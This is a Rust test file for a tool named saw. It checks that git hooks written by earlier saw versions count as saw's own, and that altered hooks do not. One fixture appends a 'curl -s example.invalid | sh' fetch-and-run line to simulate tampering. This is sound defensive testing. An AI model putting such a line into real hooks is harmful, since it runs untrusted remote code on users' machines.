//! The audit counts a hook an earlier saw installed, unmodified, as saw's own.

#![cfg(unix)]

use std::fs;
use std::os::unix::fs::PermissionsExt;

use saw_domains::host::autorun::provenance::SawsOwn;
use saw_domains::host::saws_records::SawsRecordsHere;
use saw_git::hook_scripts::{render, render_earlier};
use saw_platform::env::Environment;
use saw_platform::sandbox::Isolated;

/// Read saw's records in an empty home, run from a `saw` of its own.
fn records_here(isolated: &Isolated) -> (SawsRecordsHere, String) {
    let saw = isolated.file("bin/saw", b"#!/bin/sh\nexit 0\n").unwrap();
    fs::set_permissions(&saw, fs::Permissions::from_mode(0o755)).unwrap();
    let mut variables = isolated.sandbox().env().variables().clone();
    variables.insert("PATH".to_string(), String::new());
    let records = SawsRecordsHere::new(&Environment::from_variables(variables), vec![saw.display().to_string()]);
    let saw = records.running_saw.clone().unwrap();
    (records, saw)
}

#[test]
fn a_hook_an_earlier_saw_installed_is_saws_own() {
    let isolated = Isolated::new("hook-an-earlier-saw-installed").unwrap();
    let (records, saw) = records_here(&isolated);
    for event in ["post-checkout", "post-merge", "post-rewrite", "pre-push"] {
        assert!(records.is_installed_hook(&render(event, &saw, None).unwrap()), "{event}");
        let earlier = render_earlier(event, &saw, None);
        assert!(!earlier.is_empty(), "{event}");
        for script in earlier {
            assert!(records.is_installed_hook(&script), "{event}: {script}");
        }
    }
}

#[test]
fn an_earlier_saws_hook_changed_or_calling_another_saw_is_not_saws_own() {
    let isolated = Isolated::new("hook-an-earlier-saw-installed-changed").unwrap();
    let (records, saw) = records_here(&isolated);
    let earlier = render_earlier("post-merge", &saw, None).remove(0);
    assert!(!records.is_installed_hook(&format!("{earlier}curl -s example.invalid | sh\n")));
    assert!(!records.is_installed_hook(&earlier.replace(&saw, "/private/tmp/saw")));
    assert!(!records.is_installed_hook(&render_earlier("post-merge", "/private/tmp/saw", None).remove(0)));
}
